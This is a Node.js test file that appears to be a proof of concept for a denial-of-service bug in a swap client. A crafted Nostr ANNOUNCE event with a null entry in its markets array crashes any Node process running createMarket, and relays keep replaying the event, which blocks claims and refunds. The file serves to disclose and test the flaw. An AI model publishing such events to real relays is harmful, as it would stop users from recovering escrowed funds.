// PoC: readAnnounce throws (instead of returning null) on an ANNOUNCE whose markets array holds
// null. createMarket's board handler is async, so the throw becomes an unhandled rejection that
// RelayPool's try/catch never sees; Node 22 terminates the process. ANNOUNCE is addressable, so
// relays keep it and replay it on every (re)subscribe: a Node user client cannot run long enough to
// claim or refund. No valid EVM signature is needed (the throw happens before verifyMessage).
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { KIND, readAnnounce } from "../../src/board/events.mjs";
import { boardPublicKey, newBoardKey, signEvent } from "../../src/board/nostr.mjs";

const root = new URL("../..", import.meta.url).pathname;
const market = { iceGenesis: "aa".repeat(32), evmChainId: 31337, escrow: "0x2222222222222222222222222222222222222222" };
const ICE = `tice1${"q".repeat(58)}`;

function poisoned() {
  const sk = newBoardKey();
  const content = JSON.stringify({
    v: 1, evm: "0x4444444444444444444444444444444444444444", ice: ICE, boardKey: boardPublicKey(sk), evmChainId: market.evmChainId,
    escrow: market.escrow, iceGenesis: market.iceGenesis, validUntil: Math.floor(Date.now() / 1000) + 600, sig: "0x", markets: [null],
  });
  return signEvent(sk, { kind: KIND.ANNOUNCE, tags: [["t", "tidelock"]], content });
}

test("readAnnounce rejects with a TypeError instead of returning null", async () => {
  await assert.rejects(() => readAnnounce(poisoned(), market, "tice"), TypeError);
});

test("one poisoned ANNOUNCE kills a Node process running createMarket", () => {
  const script = `
    import { createMarket } from "${root}src/client/swap.mjs";
    const ev = ${JSON.stringify(poisoned())};
    const pool = { subscribe: (_f, onEvent) => { setTimeout(() => { try { onEvent(ev, "wss://relay"); } catch (e) { console.log("caught", e.message); } }, 10); return () => {}; } };
    createMarket({ ice: { genesisHash: "${market.iceGenesis}", hrp: "tice" }, evm: { chainId: ${market.evmChainId}, escrow: "${market.escrow}" } }, { pool, evmPub: {}, ice: {} });
    setTimeout(() => { console.log("still alive"); process.exit(0); }, 500);
  `;
  const r = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", cwd: root });
  assert.notEqual(r.status, 0, `exit ${r.status}\n${r.stdout}`);
  assert.doesNotMatch(r.stdout, /still alive/);
  assert.match(r.stderr, /TypeError/);
});
